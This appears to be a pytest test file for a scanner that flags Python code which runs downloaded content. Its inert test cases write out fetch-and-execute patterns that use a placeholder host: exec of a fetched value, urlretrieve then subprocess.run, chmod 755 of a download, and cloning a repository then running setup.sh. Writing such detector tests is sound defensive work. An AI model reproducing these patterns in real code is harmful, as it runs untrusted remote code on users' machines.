"""Where a Python file runs what it downloads (`detect/code/download_flow.py`): how a downloaded value, a file written from it, a copy, an
unpacked folder or a checkout reaches something that runs, and when a downloaded value leaves the file. Every program is inert text; hosts
do not exist. Each case gives the source and the lines on which it runs a download."""

from __future__ import annotations

import pytest

from cordon_scanner.detect.code.download_flow import PythonDownloads


def source(*lines: str) -> str:
    return "\n".join(lines) + "\n"


FETCH = 'data = urllib.request.urlopen("http://a.invalid/x").read()'
IMPORTS = "import os, shutil, stat, subprocess, urllib.request, tarfile\nfrom pathlib import Path"


class TestWhatRunsADownload:
    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            # a downloaded value handed to a dynamic run
            (source(IMPORTS, FETCH, "exec(data)"), [4]),
            (source(IMPORTS, FETCH, "eval(data)"), [4]),
            (source(IMPORTS, FETCH, "exec(compile(data, 'x', 'exec'))"), [4]),
            (source(IMPORTS, "exec('print(1)')"), []),
            # a value that is parsed or printed is data
            (source(IMPORTS, FETCH, "print(len(data))"), []),
            # a file written by urlretrieve, then run
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'subprocess.run(["/tmp/x"])',
                ),
                [4],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.system("sh /tmp/x")',
                ),
                [4],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.system("echo hi")',
                ),
                [],
            ),
            # a file written through a handle
            (
                source(
                    IMPORTS,
                    FETCH,
                    'with open("/tmp/x", "wb") as f:',
                    "    f.write(data)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            (
                source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", "wb")',
                    "f.write(data)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            (
                source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", mode="ab")',
                    "f.writelines([data])",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            (
                source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", "rb")',
                    "f.write(data)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            (
                source(
                    IMPORTS,
                    FETCH,
                    'f = open("/tmp/x", "wb")',
                    "f.write(b'other')",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            (
                source(
                    IMPORTS,
                    'r = urllib.request.urlopen("http://a.invalid/x")',
                    'with open("/tmp/x", "wb") as f:',
                    "    shutil.copyfileobj(r, f)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [6],
            ),
            # a path written by pathlib
            (
                source(
                    IMPORTS, FETCH, 'Path("/tmp/x").write_bytes(data)', 'subprocess.run(["/tmp/x"])'
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    FETCH,
                    'p = Path("/tmp/x")',
                    "p.write_text(data)",
                    'os.system("/tmp/x --go")',
                ),
                [6],
            ),
            (
                source(
                    IMPORTS,
                    FETCH,
                    'Path("/tmp/x").write_text("fixed")',
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            # a copy or a move carries it
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'shutil.copy("/tmp/x", "/tmp/y")',
                    'subprocess.run(["/tmp/y"])',
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'shutil.move("/tmp/x", "/tmp/y")',
                    'subprocess.run(["/tmp/y"])',
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'shutil.copy("/tmp/other", "/tmp/y")',
                    'subprocess.run(["/tmp/y"])',
                ),
                [],
            ),
            # an unpacked folder
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.zip", "/tmp/a.zip")',
                    'shutil.unpack_archive("/tmp/a.zip", "/tmp/d")',
                    'subprocess.run(["/tmp/d/run"])',
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.zip", "/tmp/a.zip")',
                    'shutil.unpack_archive("/tmp/a.zip", extract_dir="/tmp/d")',
                    'subprocess.run(["/tmp/d/run"])',
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.zip", "/tmp/a.zip")',
                    'shutil.unpack_archive("/tmp/a.zip")',
                    'subprocess.run(["./run"])',
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/a.tgz", "/tmp/a.tgz")',
                    'tar = tarfile.open("/tmp/a.tgz")',
                    'tar.extractall(path="/tmp/d")',
                    'subprocess.run(["/tmp/d/run"])',
                ),
                [6],
            ),
            # a checkout
            (
                source(
                    IMPORTS,
                    "import git",
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'subprocess.run(["/tmp/r/setup.sh"])',
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "http://a.invalid/r.git", "/tmp/r"])',
                    'subprocess.run(["/tmp/r/setup.sh"])',
                ),
                [4],
            ),
            (
                source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "--depth", "1", "http://a.invalid/r.git", "/tmp/r"])',
                    'subprocess.run(["/tmp/r/setup.sh"])',
                ),
                [4],
            ),
            (
                source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "http://a.invalid/r.git"])',
                    'subprocess.run(["r/setup.sh"])',
                ),
                [4],
            ),
            (
                source(
                    IMPORTS, 'subprocess.run(["git", "clone"])', 'subprocess.run(["r/setup.sh"])'
                ),
                [],
            ),
            (
                source(
                    IMPORTS, 'subprocess.run(["git", "status"])', 'subprocess.run(["r/setup.sh"])'
                ),
                [],
            ),
            # run from inside a checkout
            (
                source(
                    IMPORTS,
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'os.chdir("/tmp/r")',
                    'subprocess.run(["sh", "setup.sh"])',
                ),
                [5],
            ),
            (
                source(
                    IMPORTS,
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'os.chdir("/tmp/other")',
                    'subprocess.run(["sh", "setup.sh"])',
                ),
                [],
            ),
            (
                source(
                    IMPORTS,
                    'git.Repo.clone_from("http://a.invalid/r.git", "/tmp/r")',
                    'os.chdir("/tmp/r")',
                    'subprocess.run(["sh", "-c", "true"])',
                ),
                [],
            ),
            # making a download executable has one purpose
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/x", 0o755)',
                ),
                [4],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/x", 0o644)',
                ),
                [],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/x", stat.S_IRWXU)',
                ),
                [4],
            ),
            (
                source(
                    IMPORTS,
                    'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")',
                    'os.chmod("/tmp/other", 0o755)',
                ),
                [],
            ),
            # a runner named bare is not read as a process runner
            (source("from subprocess import run", 'run(["/tmp/x"])'), []),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert PythonDownloads.runs(text) == runs

    def test_a_file_that_does_not_parse_has_no_answer(self) -> None:
        assert PythonDownloads.runs("def (:\n") is None


class TestWhatLetsADownloadLeave:
    @pytest.mark.parametrize(
        ("text", "stays"),
        [
            # only printed, measured or logged
            (source(IMPORTS, "def f():", f"    {FETCH}", "    print(len(data))"), True),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    n = len(data)"), True),
            # returned, yielded, kept on an object, a subscript or a module name
            (source(IMPORTS, "def f():", f"    {FETCH}", "    return data"), False),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    yield data"), False),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    yield from [data]"), False),
            (source(IMPORTS, "class C: pass", "c = C()", FETCH, "c.body = data"), False),
            (source(IMPORTS, "cache = {}", FETCH, "cache['k'] = data"), False),
            (source(IMPORTS, FETCH), False),
            (
                source(IMPORTS, "def f():", f"    {FETCH}", "    local = data", "    print(local)"),
                True,
            ),
            (
                source(IMPORTS, "def f():", "    global kept", f"    {FETCH}", "    kept = data"),
                False,
            ),
            (
                source(
                    IMPORTS, "value: bytes = urllib.request.urlopen('http://a.invalid/x').read()"
                ),
                False,
            ),
            # written to a path, or handed to a call the flow does not resolve
            (source(IMPORTS, 'urllib.request.urlretrieve("http://a.invalid/x", "/tmp/x")'), False),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    unknown_call(data)"), False),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    unknown_call(body=data)"), False),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    print(data)"), True),
            (
                source(
                    IMPORTS,
                    "def f():",
                    f"    {FETCH}",
                    "    json.loads(data)",
                    "    json.dumps(data)",
                ),
                True,
            ),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    return lambda: data"), False),
            (source(IMPORTS, "def f():", f"    {FETCH}", "    g = lambda: data"), False),
            # run: reported by the run, not as a leak
            (source(IMPORTS, "def f():", f"    {FETCH}", "    exec(data)"), False),
            # a download that parses to nothing
            ("def (:\n", False),
        ],
    )
    def test_each_shape(self, text: str, stays: bool) -> None:
        assert PythonDownloads.nothing_reaches_a_sink(text) is stays


class TestTheRestOfThePythonShapes:
    DOWNLOAD = 'urllib.request.urlretrieve("http://a.invalid/x.py", "/tmp/x.py")'

    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            # a path kept in a name
            (
                source(
                    IMPORTS,
                    'X = "/tmp/x"',
                    'urllib.request.urlretrieve("http://a.invalid/x", X)',
                    "subprocess.run([X])",
                ),
                [5],
            ),
            # a loop over a download
            (
                source(
                    IMPORTS,
                    'for chunk in urllib.request.urlopen("http://a.invalid/x"):',
                    "    exec(chunk)",
                ),
                [4],
            ),
            # an open with no path, a write to a handle never opened here, a with that names no handle
            (
                source(IMPORTS, FETCH, "f = open()", "f.write(data)", 'subprocess.run(["/tmp/x"])'),
                [],
            ),
            (
                source(
                    IMPORTS,
                    'r = urllib.request.urlopen("http://a.invalid/x")',
                    "shutil.copyfileobj(r, g)",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            (
                source(
                    IMPORTS,
                    FETCH,
                    'with open("/tmp/x", "wb"):',
                    "    pass",
                    'subprocess.run(["/tmp/x"])',
                ),
                [],
            ),
            # a module loaded from a downloaded file
            (source(IMPORTS, "import runpy", DOWNLOAD, 'runpy.run_module("x")'), [5]),
            (source(IMPORTS, "import runpy", DOWNLOAD, 'runpy.run_module("other")'), []),
            (source(IMPORTS, "import runpy", DOWNLOAD, 'runpy.run_path("/tmp/x.py")'), [5]),
            (
                source(
                    IMPORTS,
                    "import importlib.util",
                    DOWNLOAD,
                    'spec = importlib.util.spec_from_file_location("x", "/tmp/x.py")',
                    "m = importlib.util.module_from_spec(spec)",
                    "spec.loader.exec_module(m)",
                ),
                [7],
            ),
            (
                source(
                    IMPORTS,
                    DOWNLOAD,
                    "loader = SourceFileLoader('x', '/tmp/x.py')",
                    "loader.load_module()",
                ),
                [5],
            ),
            (source(IMPORTS, "for x in [1, 2]:", "    exec('pass')"), []),
            (
                source(
                    IMPORTS,
                    'subprocess.run(["git", "clone", "--help"])',
                    'subprocess.run(["r/setup.sh"])',
                ),
                [],
            ),
            # a call that is not a name or an attribute
            (source(IMPORTS, FETCH, "handlers['a']()()", "print(1)"), []),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert PythonDownloads.runs(text) == runs

    def test_a_bare_return_leaves_nothing(self) -> None:
        assert PythonDownloads.nothing_reaches_a_sink(source("def f():", "    return")) is True
